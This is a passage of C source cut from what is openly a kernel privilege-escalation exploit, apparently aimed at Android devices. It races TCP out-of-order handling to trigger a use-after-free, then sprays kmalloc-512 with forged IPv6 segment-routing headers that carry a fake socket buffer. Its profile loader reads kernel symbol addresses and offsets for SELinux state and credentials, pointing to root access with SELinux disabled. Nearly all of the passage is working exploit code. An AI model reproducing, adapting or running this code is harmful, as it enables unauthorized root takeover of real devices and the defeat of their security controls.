						olds, old_count);
				}
		}
		sched_yield();
	}
	pthread_join(v_id, NULL);
	v_joined = true;
	pthread_join(q_id, NULL);
	q_joined = true;
	{
		uint64_t ooo_deadline =
			(uint64_t)uar_now_ns() / 1000000ULL + 1ULL;

		for (;;) {
			unsigned int o = 0;

			if (uar_read_ooo_packets(victim_fd, &o) == 0 &&
			    o != 0U) {
					if (ooo_first_ns == 0) {
						ooo_first_ns = uar_now_ns();
						ooo_before_old =
							uar_any_old_inflight(
								olds,
								old_count);
					}
				break;
			}
			if ((uint64_t)uar_now_ns() / 1000000ULL >=
			    ooo_deadline)
				break;
			uar_pause_us(20);
		}
	}
	{
		int ie = uar_read_ooo_packets(victim_fd, &victim_ooo);
		bool candidate = ie == 0 && q_lane.v_done &&
				 q_lane.peer_inflight_sampled &&
				 q_lane.peer_inflight_at_v &&
				 victim_ooo != 0U;
		bool connected = v_lane.error == 0 && q_lane.error == 0;
		bool usable = candidate && connected && q_lane.l_before_v;
		bool old_ok = false, root = false;
		uint64_t base_ns = olds[0].armed_ns;
		int old_err_any = uar_old_first_error(olds, old_count);
		long long p_us = olds[0].done_ns > base_ns ?
			(long long)((olds[0].done_ns - base_ns) / 1000ULL) : -1;
		long long v_us = q_lane.v_send_ns > base_ns ?
			(long long)((q_lane.v_send_ns - base_ns) / 1000ULL) : -1;
		long long ms_us = morph_start_ns > base_ns ?
			(long long)((morph_start_ns - base_ns) / 1000ULL) : -1;
		long long md_us = morph_done_ns > base_ns ?
			(long long)((morph_done_ns - base_ns) / 1000ULL) : -1;
		long long cs_us = q_lane.conn_start_ns > base_ns ?
			(long long)((q_lane.conn_start_ns - base_ns) / 1000ULL) : -1;
		long long cr_us = q_lane.conn_ret_ns > base_ns ?
			(long long)((q_lane.conn_ret_ns - base_ns) / 1000ULL) : -1;
		long long ls_us = q_lane.l_send_done_ns > base_ns ?
			(long long)((q_lane.l_send_done_ns - base_ns) / 1000ULL) : -1;
		long long vd_us = q_lane.v_send_done_ns > base_ns ?
			(long long)((q_lane.v_send_done_ns - base_ns) / 1000ULL) : -1;
		long long cd_us = q_lane.conn_done_ns > base_ns ?
			(long long)((q_lane.conn_done_ns - base_ns) / 1000ULL) : -1;
		long long oo_us = ooo_first_ns > base_ns ?
			(long long)((ooo_first_ns - base_ns) / 1000ULL) : -1;
		long long vcs_us = v_lane.conn_start_ns > base_ns ?
			(long long)((v_lane.conn_start_ns - base_ns) / 1000ULL) : -1;
		long long vcr_us = v_lane.conn_ret_ns > base_ns ?
			(long long)((v_lane.conn_ret_ns - base_ns) / 1000ULL) : -1;

		if (usable) {
			int shield = 200;
			int se = setsockopt(victim_fd, IPPROTO_IPV6,
					    IPV6_MINHOPCOUNT, &shield,
					    sizeof(shield));
			uint64_t old_deadline =
				(uint64_t)uar_now_ns() / 1000000ULL +
				UAR_BARRIER_TIMEOUT_MS;

			while (!uar_all_old_done(olds, old_count) &&
			       (uint64_t)uar_now_ns() / 1000000ULL < old_deadline) {
				if (ooo_first_ns == 0) {
					unsigned int o = 0;

					if (uar_read_ooo_packets(victim_fd, &o) == 0 &&
					    o != 0U) {
						ooo_first_ns = uar_now_ns();
						ooo_before_old = true;
					}
				}
				sched_yield();
			}
			for (i = 0; i < old_count; i++) {
				if (old_started[i] && !old_joined[i]) {
					pthread_join(old_ids[i], NULL);
					old_joined[i] = true;
				}
			}
			old_ok = uar_any_old_ok(olds, old_count);
			p_us = olds[0].done_ns > base_ns ?
				(long long)((olds[0].done_ns - base_ns) / 1000ULL) :
				-1;
			{
				int pe = 0, me = 0;
				uint64_t poll_start = uar_now_ns();
					uint64_t poll_deadline =
						(uint64_t)uar_now_ns() / 1000000ULL + 2ULL;

					for (;;) {
						pe = uar_read_ooo_packets(victim_fd,
									  &ooo_after);
						me = uar_read_meminfo(victim_fd, &rmem,
								      &backlog);
						if (me == 0 && rmem == 0U && pe == 0)
							break;
						if ((uint64_t)uar_now_ns() / 1000000ULL >=
						    poll_deadline)
							break;
						uar_pause_us(50);
					}
				root = old_ok && se == 0 && pe == 0 &&
				       ooo_after != 0U && me == 0 &&
				       rmem == 0U && backlog == 0U;
				printf("[*] rootpoll: rmem=%u backlog=%u pe=%d "
				       "t=%llu us\n", rmem, backlog, pe,
				       (unsigned long long)((uar_now_ns() -
							     poll_start) / 1000ULL));
			}
			printf("[*] race gate: port=%u v_ooo=%u after=%u rmem=%u "
			       "backlog=%u v_err=%d q_err=%d old_err=%d "
			       "l_before_v=%d inflight=%d usable=%d root=%d "
			       "p_us=%lld v_us=%lld ms_us=%lld md_us=%lld "
			       "vcs_us=%lld vcr_us=%lld "
			       "cs_us=%lld cr_us=%lld ls_us=%lld vd_us=%lld "
			       "cd_us=%lld el=%zd ev=%zd oo_us=%lld "
			       "ooo_before=%d\n",
			       victim_port,
			       victim_ooo, ooo_after, rmem, backlog,
			       v_lane.error, q_lane.error,
			       old_err_any, q_lane.l_before_v,
			       q_lane.peer_inflight_at_v, usable, root,
			       p_us, v_us, ms_us, md_us, vcs_us, vcr_us,
			       cs_us, cr_us, ls_us,
			       vd_us, cd_us, q_lane.early_l, q_lane.early_v,
			       oo_us, ooo_before_old);
		} else {
			printf("[*] race miss: port=%u v_ooo=%u v_err=%d q_err=%d "
			       "old_err=%d l_before_v=%d v_done=%d "
			       "inflight=%d usable=%d p_us=%lld v_us=%lld "
			       "ms_us=%lld md_us=%lld vcs_us=%lld vcr_us=%lld "
			       "cs_us=%lld cr_us=%lld "
			       "ls_us=%lld vd_us=%lld cd_us=%lld el=%zd ev=%zd "
			       "oo_us=%lld ooo_before=%d\n",
			       victim_port,
			       victim_ooo, v_lane.error, q_lane.error,
			       old_err_any, q_lane.l_before_v,
			       q_lane.v_done, q_lane.peer_inflight_at_v,
			       usable, p_us, v_us, ms_us, md_us, vcs_us, vcr_us,
			       cs_us, cr_us,
			       ls_us, vd_us, cd_us, q_lane.early_l,
			       q_lane.early_v, oo_us, ooo_before_old);
		}
		if (!usable || !root) {
			/* Only rounds that actually released the victim skb
			 * accounting can carry the stale-OOO hazard. Keeping
			 * every morphed socket would accumulate stale OOO trees
			 * that the TCP stack later purges on timeout. */
			if (usable && rmem == 0U)
				hold_fds = true;
			goto safe_out;
		}
	}
	if (out) {
		out->victim_fd = victim_fd;
		out->q_fd = q_fd;
		out->old_fd = olds[0].fd;
		out->old_count = old_count;
		for (i = 0; i < old_count; i++)
			out->old_fds[i] = olds[i].fd;
		out->hazardous = true;
		out->victim_ooo = ooo_after;
	}
	return 0;

safe_out:
	for (i = 0; i < old_count; i++) {
		if (old_started[i] && !old_joined[i]) {
			atomic_store(&olds[i].go, 1);
			pthread_join(old_ids[i], NULL);
			old_joined[i] = true;
		}
	}
	if (v_started && !v_joined) {
		atomic_store(&v_lane.go, 1);
		pthread_join(v_id, NULL);
		v_joined = true;
	}
	if (q_started && !q_joined) {
		atomic_store(&q_lane.go, 1);
		pthread_join(q_id, NULL);
		q_joined = true;
	}
	if (morphed && hold_fds) {
		/* A hazardous morphed round may still hold a stale OOO tree.
		 * Keep its descriptors open for the lifetime of this process
		 * instead of closing them here, which can trigger a purge of
		 * freed skbs. */
		uar_quarantine_fd(q_fd);
		q_fd = -1;
		uar_quarantine_fd(victim_fd);
		victim_fd = -1;
		for (i = 0; i < old_count; i++) {
			uar_quarantine_fd(olds[i].fd);
			olds[i].fd = -1;
		}
	}
	if (q_fd >= 0)
		close(q_fd);
	if (victim_fd >= 0)
		close(victim_fd);
	for (i = 0; i < old_count; i++) {
		if (olds[i].fd >= 0)
			close(olds[i].fd);
	}
	return -1;
}

static void uar_close_pair(struct uar_pair *pair)
{
	if (pair->tx >= 0) {
		close(pair->tx);
		pair->tx = -1;
	}
	if (pair->rx >= 0) {
		close(pair->rx);
		pair->rx = -1;
	}
}

static unsigned int uar_make_guards(struct uar_pair *guards, unsigned int want)
{
	struct sockaddr_in6 addr;
	socklen_t length = sizeof(addr);
	int one = 1;
	int lfd;
	unsigned int i;
	int saved_errno = 0;

	for (i = 0; i < want; i++) {
		guards[i].tx = -1;
		guards[i].rx = -1;
	}
	lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0)
		return 0;
	setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_addr = in6addr_loopback;
	addr.sin6_port = 0;
	if (bind(lfd, (struct sockaddr *)&addr, sizeof(addr)) ||
	    listen(lfd, 64) ||
	    getsockname(lfd, (struct sockaddr *)&addr, &length)) {
		saved_errno = errno;
		close(lfd);
		errno = saved_errno;
		return 0;
	}
	for (i = 0; i < want; i++) {
		int cfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
		int sfd;

		if (cfd < 0)
			break;
		if (connect(cfd, (struct sockaddr *)&addr, sizeof(addr))) {
			saved_errno = errno;
			close(cfd);
			errno = saved_errno;
			break;
		}
		sfd = accept(lfd, NULL, NULL);
		if (sfd < 0) {
			saved_errno = errno;
			close(cfd);
			errno = saved_errno;
			break;
		}
		setsockopt(sfd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
		setsockopt(cfd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
		guards[i].tx = cfd;
		guards[i].rx = sfd;
	}
	close(lfd);
	return i;
}

static void uar_close_guards(struct uar_pair *guards, unsigned int count)
{
	unsigned int i;

	for (i = 0; i < count; i++)
		uar_close_pair(&guards[i]);
}

static int uar_wait_guards_held(struct uar_pair *guards, unsigned int first,
				unsigned int end)
{
	unsigned char settled[UAR_GUARD_COUNT];
	uint64_t deadline = (uint64_t)uar_now_ns() / 1000000ULL + 5000ULL;
	unsigned int remaining = end - first;
	unsigned int i;

	memset(settled, 0, sizeof(settled));
	while (remaining != 0U) {
		for (i = first; i < end; i++) {
			struct tcp_info info;
			socklen_t size = sizeof(info);
			unsigned int bit = i - first;
			int queued = 0;

			if (settled[bit] != 0U)
				continue;
			memset(&info, 0, sizeof(info));
			if (ioctl(guards[i].rx, FIONREAD, &queued) != 0)
				return -1;
			if (getsockopt(guards[i].tx, IPPROTO_TCP, TCP_INFO,
				       &info, &size) != 0)
				return -1;
			if (queued == 1 && info.tcpi_unacked == 0U) {
				settled[bit] = 1U;
				remaining--;
			}
		}
		if (remaining == 0U)
			break;
		if ((uint64_t)uar_now_ns() / 1000000ULL >= deadline)
			return -1;
		sched_yield();
	}
	return 0;
}

static int uar_arm_guards(struct uar_pair *guards, unsigned int first,
			  unsigned int end)
{
	unsigned int i;

	for (i = first; i < end; i++) {
		unsigned char byte = (unsigned char)i;
		uint64_t deadline = (uint64_t)uar_now_ns() / 1000000ULL +
				    2000ULL;

		for (;;) {
			ssize_t sent = send(guards[i].tx, &byte, 1,
					    MSG_DONTWAIT | MSG_NOSIGNAL);

			if (sent == 1)
				break;
			if (sent < 0 && errno == EINTR)
				continue;
			if (sent < 0 &&
			    (errno == EAGAIN || errno == EWOULDBLOCK)) {
				if ((uint64_t)uar_now_ns() / 1000000ULL >=
				    deadline)
					return -1;
				sched_yield();
				continue;
			}
			return -1;
		}
	}
	return uar_wait_guards_held(guards, first, end);
}

static int uar_drain_guard(struct uar_pair *pair)
{
	uint64_t deadline = (uint64_t)uar_now_ns() / 1000000ULL + 2000ULL;
	unsigned char byte;

	for (;;) {
		ssize_t received = recv(pair->rx, &byte, 1, MSG_DONTWAIT);

		if (received == 1)
			return 0;
		if (received < 0 &&
		    (errno == EINTR || errno == EAGAIN ||
		     errno == EWOULDBLOCK)) {
			if ((uint64_t)uar_now_ns() / 1000000ULL >= deadline)
				return -1;
			sched_yield();
			continue;
		}
		return -1;
	}
}

static int uar_drain_guards(struct uar_pair *guards, unsigned int first,
			    unsigned int end)
{
	unsigned int i;

	for (i = first; i < end; i++) {
		if (uar_drain_guard(&guards[i]))
			return -1;
	}
	return 0;
}

static int uar_drain_guards_reverse(struct uar_pair *guards, unsigned int first,
				    unsigned int end)
{
	unsigned int i;

	for (i = end; i > first; i--) {
		if (uar_drain_guard(&guards[i - 1U]))
			return -1;
	}
	return 0;
}

static int uar_reclaim_reserved_guards(struct uar_pair *guards,
				       const int reclaim_cpus[UAR_RECLAIM_CPUS])
{
	unsigned int i;

	for (i = 0; i < UAR_RECLAIM_CPUS; i++) {
		unsigned int first = UAR_PRE_GUARD_COUNT -
				     (i + 1U) * UAR_RECLAIM_GUARDS_PER_CPU;
		unsigned int end = first + UAR_RECLAIM_GUARDS_PER_CPU;
		unsigned int remote_first = end - UAR_REMOTE_KICK_PER_CPU;
		unsigned int donor = (i + 1U) % UAR_RECLAIM_CPUS;

		if (uar_pin(reclaim_cpus[donor]))
			return -1;
		if (uar_drain_guards_reverse(guards, remote_first, end))
			return -1;
	}
	uar_pause_us(UAR_DEFER_SETTLE_US);
	for (i = 0; i < UAR_RECLAIM_CPUS; i++) {
		unsigned int first = UAR_PRE_GUARD_COUNT -
				     (i + 1U) * UAR_RECLAIM_GUARDS_PER_CPU;
		unsigned int end = first + UAR_LOCAL_TAIL_PER_CPU;

		if (uar_pin(reclaim_cpus[i]))
			return -1;
		if (uar_drain_guards_reverse(guards, first, end))
			return -1;
	}
	return 0;
}

static void uar_put_u64(unsigned char *data, size_t off, uint64_t value)
{
	memcpy(data + off, &value, sizeof(value));
}

static void uar_put_u32(unsigned char *data, size_t off, uint32_t value)
{
	memcpy(data + off, &value, sizeof(value));
}

static uint64_t uar_reloc(uint64_t stock, uint64_t slide)
{
	return stock + slide;
}

static void uar_raise_nofile(void)
{
	struct rlimit limit;
	const rlim_t want = 32768;

	if (getrlimit(RLIMIT_NOFILE, &limit) != 0)
		return;
	if (limit.rlim_cur >= want)
		return;
	limit.rlim_cur = limit.rlim_max < want ? limit.rlim_max : want;
	(void)setrlimit(RLIMIT_NOFILE, &limit);
}

static const char *uar_trim(char *s)
{
	char *end;

	while (*s == ' ' || *s == '\t' || *s == '\r' || *s == '\n')
		s++;
	end = s + strlen(s);
	while (end > s && (end[-1] == ' ' || end[-1] == '\t' ||
			   end[-1] == '\r' || end[-1] == '\n'))
		*--end = '\0';
	return s;
}

static int uar_parse_u64(const char *s, uint64_t *out)
{
	char *end = NULL;
	unsigned long long value;

	if (!s || !*s)
		return -1;
	errno = 0;
	value = strtoull(s, &end, 0);
	if (errno || end == s || *end != '\0')
		return -1;
	*out = (uint64_t)value;
	return 0;
}

static int uar_load_profile(const char *path)
{
	FILE *f;
	char line[512];
	char release[128] = "";
	uint32_t seen = 0;
	const uint32_t need = 0xffffU;
	uint32_t skb2_obj, fcl_ref_obj;
	uint64_t value;
	struct utsname uts;

	f = fopen(path, "r");
	if (!f) {
		printf("[!] profile open failed: %s errno=%d\n", path, errno);
		return -1;
	}
	while (fgets(line, sizeof(line), f)) {
		char *hash = strchr(line, '#');
		char *eq;
		const char *key;
		const char *val;

		if (hash)
			*hash = '\0';
		eq = strchr(line, '=');
		if (!eq)
			continue;
		*eq = '\0';
		key = uar_trim(line);
		val = uar_trim(eq + 1);
		if (!key[0] || !val[0])
			continue;
		if (strcmp(key, "release") == 0) {
			snprintf(release, sizeof(release), "%s", val);
			seen |= 1U << 0;
		} else if (strcmp(key, "kmi") == 0) {
			snprintf(uar_kmi, sizeof(uar_kmi), "%s", val);
			seen |= 1U << 15;
		} else if (uar_parse_u64(val, &value) == 0) {
			if (strcmp(key, "selinux_state") == 0) {
				uar_stock_selinux_state = value;
				seen |= 1U << 1;
			} else if (strcmp(key, "sock_rmem_free_cfi_jt") == 0) {
				uar_stock_sock_rmem_free_jt = value;
				seen |= 1U << 2;
			} else if (strcmp(key, "cred_site_link") == 0) {
				uar_cred_site_link = value;
				seen |= 1U << 3;
			} else if (strcmp(key, "cred_cap_effective") == 0) {
				uar_off_cred_cap_eff = (uint32_t)value;
				seen |= 1U << 4;
			} else if (strcmp(key, "selinux_enforcing") == 0) {
				uar_off_selinux_enforcing = (uint32_t)value;
				seen |= 1U << 5;
			} else if (strcmp(key, "skb_sk") == 0) {
				uar_off_skb_sk = (uint32_t)value;
				seen |= 1U << 6;
			} else if (strcmp(key, "skb_destructor") == 0) {
				uar_off_skb_destructor = (uint32_t)value;
				seen |= 1U << 7;
			} else if (strcmp(key, "skb_truesize") == 0) {
				uar_off_skb_truesize = (uint32_t)value;
				seen |= 1U << 8;
			} else if (strcmp(key, "skb_users") == 0) {
				uar_off_skb_users = (uint32_t)value;
				seen |= 1U << 9;
			} else if (strcmp(key, "skb_fclone_byte") == 0) {
				uar_off_skb_fclone_byte = (uint32_t)value;
				seen |= 1U << 10;
			} else if (strcmp(key, "skbuff_fclones_skb2") == 0) {
				skb2_obj = (uint32_t)value;
				seen |= 1U << 11;
			} else if (strcmp(key, "skbuff_fclones_ref") == 0) {
				fcl_ref_obj = (uint32_t)value;
				seen |= 1U << 12;
			} else if (strcmp(key, "sock_sk_rmem_alloc") == 0) {
				uar_off_sock_sk_rmem_alloc = (uint32_t)value;
				seen |= 1U << 13;
			} else if (strcmp(key, "txopt_hdr") == 0) {
				uar_txopt_hdr = (uint32_t)value;
				seen |= 1U << 14;
			}
		}
	}
	fclose(f);
	if ((seen & need) != need) {
		printf("[!] profile missing fields mask=%#x\n", need & ~seen);
		return -2;
	}
	if (uname(&uts) == 0 && strcmp(uts.release, release) != 0) {
		/* KernelSU spoof_release hides the trailing "-dirty". */
		size_t rl = strlen(release), ul = strlen(uts.release);
		int match = (rl > 6 && ul == rl - 6 &&
			     strcmp(release + rl - 6, "-dirty") == 0 &&
			     strncmp(release, uts.release, ul) == 0) ||
			    (ul > 6 && rl == ul - 6 &&
			     strcmp(uts.release + ul - 6, "-dirty") == 0 &&
			     strncmp(uts.release, release, rl) == 0);
		if (!match) {
			printf("[!] profile release mismatch: profile=%s running=%s\n",
			       release, uts.release);
			return -3;
		}
	}
	if ((uar_stock_selinux_state >> 48) != UAR_KERNEL_TAG ||
	    (uar_stock_sock_rmem_free_jt >> 48) != UAR_KERNEL_TAG ||
	    (uar_cred_site_link >> 48) != UAR_KERNEL_TAG) {
		printf("[!] profile has invalid kernel symbol address\n");
		return -4;
	}
	if (uar_txopt_hdr < 0x10U || uar_txopt_hdr > 0x100U ||
	    skb2_obj <= uar_txopt_hdr || fcl_ref_obj <= uar_txopt_hdr) {
		printf("[!] profile has invalid txoptions/fclones layout\n");
		return -5;
	}
	uar_fake_skb_buf_off = skb2_obj - uar_txopt_hdr;
	uar_fcl_ref_buf_off = fcl_ref_obj - uar_txopt_hdr;
	if (uar_fake_skb_buf_off + uar_off_skb_destructor + 8U > UAR_SRH_LEN ||
	    uar_fake_skb_buf_off + uar_off_skb_sk + 8U > UAR_SRH_LEN ||
	    uar_fake_skb_buf_off + uar_off_skb_truesize + 4U > UAR_SRH_LEN ||
	    uar_fake_skb_buf_off + uar_off_skb_users + 4U > UAR_SRH_LEN ||
	    uar_fake_skb_buf_off + uar_off_skb_fclone_byte >= UAR_SRH_LEN ||
	    uar_fcl_ref_buf_off + 4U > UAR_SRH_LEN) {
		printf("[!] profile offsets exceed SRH buffer\n");
		return -6;
	}
	uar_cred_site_low21 = (uint32_t)(uar_cred_site_link & UAR_SITE_LOW_MASK);
	printf("[+] profile=%s release=%s selinux_state=%#llx cfi_jt=%#llx cred_site=%#llx\n",
	       path, release, (unsigned long long)uar_stock_selinux_state,
	       (unsigned long long)uar_stock_sock_rmem_free_jt,
	       (unsigned long long)uar_cred_site_link);
	printf("[+] kmi=%s\n", uar_kmi[0] ? uar_kmi : "(unset)");
	return 0;
}

static void uar_build_fake_srh(struct uar_srh_buf *srh, uint64_t slide,
			       uint64_t target, uint32_t delta)
{
	const size_t fake = uar_fake_skb_buf_off;
	uint64_t destructor =
		uar_reloc(uar_stock_sock_rmem_free_jt, slide);
	uint64_t sk = target - uar_off_sock_sk_rmem_alloc;

	memset(srh, 0, sizeof(*srh));
	/* Raw SRv6 header for IPV6_RTHDR: ipv6_set_opt_hdr() copies the exact
	 * 448-byte buffer into sizeof(ipv6_txoptions)+448 = 512 bytes at
	 * object+0x40, so fake skb2 lands at object+0xf0 = buffer+0xb0. */
	srh->data[0] = 59U; /* nexthdr */
	srh->data[1] = UAR_SRH_HDRLEN;
	srh->data[2] = UAR_SRH_TYPE_SRV6;
	srh->data[3] = 0U; /* segments_left */
	srh->data[4] = UAR_SRH_FIRST_SEG;
	srh->data[5] = 0U; /* flags */
	srh->data[6] = 0U;
	srh->data[7] = 0U; /* tag */
	srh->data[UAR_SRH_TLV_LEN_OFF] = 6U; /* one 8-byte TLV */
	/* fake skb2 lands at txoptions object+0xf0 == buffer offset 0xb0 */
	uar_put_u64(srh->data, fake + uar_off_skb_sk, sk);
	uar_put_u64(srh->data, fake + uar_off_skb_destructor, destructor);
	uar_put_u32(srh->data, fake + uar_off_skb_truesize, delta);
	/* kfree_skb() requires users == 1 to reach skb_release_head_state(). */
	uar_put_u32(srh->data, fake + uar_off_skb_users, 1U);
	/* zero: refdst 0x58, nfct 0x68, head 0xd0, active_ext 0x7f */
	srh->data[fake + uar_off_skb_fclone_byte] = 0x08U; /* fclone=2 */
	uar_put_u32(srh->data, uar_fcl_ref_buf_off, 2U);
}

static void uar_spray_reset(void)
{
	unsigned int i;

	for (i = 0; i < uar_spray_count; i++) {
		if (uar_spray_fds[i] >= 0)
			close(uar_spray_fds[i]);
		uar_spray_fds[i] = -1;
	}
	uar_spray_count = 0;
}

static void uar_filler_reset(void)
{
	unsigned int i;

	for (i = 0; i < uar_filler_count; i++) {
		if (uar_filler_fds[i] >= 0)
			close(uar_filler_fds[i]);
		uar_filler_fds[i] = -1;
	}
	uar_filler_count = 0;
}

static int uar_spray_cpu(unsigned int cpu, const struct uar_srh_buf *srh,
			 unsigned int want, unsigned int *sent)
{
	unsigned int i;

	*sent = 0;
	if (uar_pin((int)cpu))
		return -1;
	for (i = 0; i < want && uar_spray_count < UAR_SPRAY_TOTAL; i++) {
		int fd = socket(AF_INET6, SOCK_DGRAM | SOCK_CLOEXEC, 0);

		if (fd < 0)
			return -1;
		if (setsockopt(fd, IPPROTO_IPV6, UAR_IPV6_RTHDR, srh->data,
			       UAR_SRH_LEN)) {
			int saved = errno;

			close(fd);
			errno = saved;
			return -1;
		}
		uar_spray_fds[uar_spray_count++] = fd;
		(*sent)++;
	}
	return 0;
}

static int uar_purge_parent(int victim_fd)
{
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };

	return connect(victim_fd, &unspec, sizeof(unspec));
}

static uint16_t uar_alloc_port_offset(void)
{
	unsigned int slot = uar_port_slot++ % UAR_PORT_SLOTS;

	return (uint16_t)(slot * 32U);
}

struct uar_keeper {
	int cpu;
	atomic_int ready;
	atomic_int ok;
	atomic_int stop;
};

static void *uar_keeper_thread(void *opaque)
{
	struct uar_keeper *k = opaque;

	(void)setpriority(PRIO_PROCESS, 0, 19);
	if (uar_pin(k->cpu)) {
		atomic_store(&k->ok, 0);
		atomic_store(&k->ready, 1);
		return NULL;
	}
	atomic_store(&k->ok, 1);
	atomic_store(&k->ready, 1);
	while (!atomic_load(&k->stop))
		asm volatile("" ::: "memory");
	return NULL;
}

static int uar_start_keepers(struct uar_keeper *k, pthread_t *ids,
			     const int *cpus, unsigned int count)
{
	unsigned int i;

	for (i = 0; i < count; i++) {
		memset(&k[i], 0, sizeof(k[i]));
		k[i].cpu = cpus[i];
		if (pthread_create(&ids[i], NULL, uar_keeper_thread, &k[i])) {
			while (i > 0) {
				i--;
				atomic_store(&k[i].stop, 1);
				pthread_join(ids[i], NULL);
			}
			return -1;
		}
	}
	for (i = 0; i < count; i++) {
		while (!atomic_load(&k[i].ready))
			sched_yield();
		if (!atomic_load(&k[i].ok)) {
			unsigned int j;

			for (j = 0; j < count; j++)
				atomic_store(&k[j].stop, 1);
			for (j = 0; j < count; j++)
				pthread_join(ids[j], NULL);
			return -1;
		}
	}
	return 0;
}

static void uar_stop_keepers(struct uar_keeper *k, pthread_t *ids,
			     unsigned int count)
{
	unsigned int i;

	for (i = 0; i < count; i++)
		atomic_store(&k[i].stop, 1);
	for (i = 0; i < count; i++)
		pthread_join(ids[i], NULL);
}

static int uar_exploit_stage(const struct sock_filter *program,
			     uint64_t target, uint32_t delta)
{
	int reclaim_cpus[UAR_RECLAIM_CPUS];
	int keeper_cpus[UAR_KEEPER_MAX];
	unsigned int keeper_count = 0;
	struct uar_keeper keepers[UAR_KEEPER_MAX];
	pthread_t keeper_ids[UAR_KEEPER_MAX];
	bool keepers_on = false;
	struct uar_pair *guards = NULL;
	struct uar_srh_buf srh;
	struct uar_race_result race;
	unsigned int guard_count = 0;
	unsigned int sent = 0;
	unsigned int i;
	int ret = -1;
	uint16_t port_offset;
	uint64_t t0 = uar_now_ns(), t1;
	unsigned int stage_delay = uar_delay_us;

	memset(&race, 0, sizeof(race));
	race.victim_fd = -1;
	race.q_fd = -1;
	race.old_fd = -1;
	race.old_count = 0;
	for (i = 0; i < UAR_OLD_MAX; i++)
		race.old_fds[i] = -1;
	guards = calloc(UAR_GUARD_COUNT, sizeof(*guards));
	if (!guards)
		return -1;
	for (i = 0; i < UAR_GUARD_COUNT; i++) {
		guards[i].tx = -1;
		guards[i].rx = -1;
	}
	uar_expand_affinity();
	if (uar_pick_cpus()) {
		printf("[!] fewer than 4 active cpus\n");
		goto out;
	}
	reclaim_cpus[0] = uar_cpu_q;
	reclaim_cpus[1] = uar_cpu_v;
	reclaim_cpus[2] = uar_cpu_morph;
	reclaim_cpus[3] = uar_cpu_old;
	keeper_cpus[keeper_count++] = uar_cpu_q;
	keeper_cpus[keeper_count++] = uar_cpu_v;
	keeper_cpus[keeper_count++] = uar_cpu_morph;
	for (i = 0; i < uar_old_cpu_count && keeper_count < UAR_KEEPER_MAX;
	     i++) {
		unsigned int k;
		int dup = 0;

		for (k = 0; k < keeper_count; k++)
			if (keeper_cpus[k] == uar_old_cpus[i])
				dup = 1;
		if (!dup)
			keeper_cpus[keeper_count++] = uar_old_cpus[i];
	}
	if (uar_start_keepers(keepers, keeper_ids, keeper_cpus,
			      keeper_count)) {
		printf("[!] keepers failed to hold cpus\n");
		goto out;
	}
	keepers_on = true;
	printf("[*] stage cpus old0=%d oldn=%u morph=%d v=%d q=%d dly=%u\n",
	       uar_cpu_old, uar_old_cpu_count, uar_cpu_morph, uar_cpu_v,
	       uar_cpu_q, stage_delay);
	if (uar_pin(reclaim_cpus[0])) {
		printf("[!] stage pin q cpu failed errno=%d\n", errno);
		goto out;
	}
	guard_count = uar_make_guards(guards, UAR_GUARD_COUNT);
	if (guard_count < UAR_GUARD_COUNT) {
		printf("[!] guards only %u/%u errno=%d\n", guard_count,
		       UAR_GUARD_COUNT, errno);
		goto out;
	}
	t1 = uar_now_ns();
	printf("[*] stage: guards made in %llu ms\n",
	       (unsigned long long)((t1 - t0) / 1000000ULL));
	t0 = t1;
	if (uar_arm_guards(guards, 0, UAR_FIRST_DRAIN_COUNT)) {
		printf("[!] arm prime guards failed\n");
		goto out;
	}
	for (i = 0; i < UAR_RECLAIM_CPUS; i++) {
		unsigned int first = UAR_PRE_GUARD_COUNT -
				     (i + 1U) * UAR_RECLAIM_GUARDS_PER_CPU;
		unsigned int end = first + UAR_RECLAIM_GUARDS_PER_CPU;

		if (uar_pin(reclaim_cpus[i])) {
			printf("[!] stage pin reclaim cpu=%d failed\n",
			       reclaim_cpus[i]);
			goto out;
		}
		if (uar_arm_guards(guards, first, end)) {
			printf("[!] arm reserved guard chunk %u failed\n", i);
			goto out;
		}
	}
	port_offset = uar_alloc_port_offset();
	t1 = uar_now_ns();
	printf("[*] stage: pre-armed in %llu ms\n",
	       (unsigned long long)((t1 - t0) / 1000000ULL));
	t0 = t1;
	if (uar_race(program, port_offset, stage_delay, uar_lead_ns,
		     &race)) {
		/* Non-hazardous miss; descriptor ownership stays local. */
		goto out;
	}
	t1 = uar_now_ns();
	printf("[*] stage: race+guards in %llu ms\n",
	       (unsigned long long)((t1 - t0) / 1000000ULL));
	uar_build_fake_srh(&srh, uar_slide, target, delta);
	printf("[*] hazard: post-arm\n");
	if (uar_pin(reclaim_cpus[0])) {
		printf("[!] stage pin q cpu after race failed errno=%d\n",
		       errno);
		goto hazard_out;
	}
	if (uar_arm_guards(guards, UAR_PRE_GUARD_COUNT, guard_count)) {
		printf("[!] arm post guards failed\n");
		goto hazard_out;
	}
	printf("[*] hazard: post-armed, drain first\n");
	if (uar_drain_guards(guards, 0, UAR_FIRST_DRAIN_COUNT)) {
		printf("[!] drain first 448 guards failed\n");
		goto hazard_out;
	}
	printf("[*] hazard: fill kmalloc512\n");
	if (uar_pin(reclaim_cpus[0])) {
		printf("[!] stage pin q cpu for filler failed errno=%d\n", errno);
		goto hazard_out;
	}
	{
		unsigned int part = 0;

		if (uar_spray_cpu((unsigned int)reclaim_cpus[0], &srh,
				  UAR_FILLER_COUNT, &part) ||
		    part == 0U) {
			printf("[!] filler spray failed part=%u errno=%d\n",
			       part, errno);
			goto hazard_out;
		}
		printf("[*] hazard: filled %u kmalloc512 objects\n", part);
	}
	printf("[*] hazard: close q\n");
	{
		struct linger abortive = { .l_onoff = 1, .l_linger = 0 };

		if (setsockopt(race.q_fd, SOL_SOCKET, SO_LINGER, &abortive,
			       sizeof(abortive)))
			printf("[!] q linger errno=%d\n", errno);
		close(race.q_fd);
		race.q_fd = -1;
	}
	printf("[*] hazard: drain post\n");
	if (uar_drain_guards_reverse(guards, UAR_PRE_GUARD_COUNT,
				     guard_count)) {
		printf("[!] drain post guards failed\n");
		goto hazard_out;
	}
	printf("[*] hazard: reclaim reserved\n");
	if (uar_reclaim_reserved_guards(guards, reclaim_cpus)) {
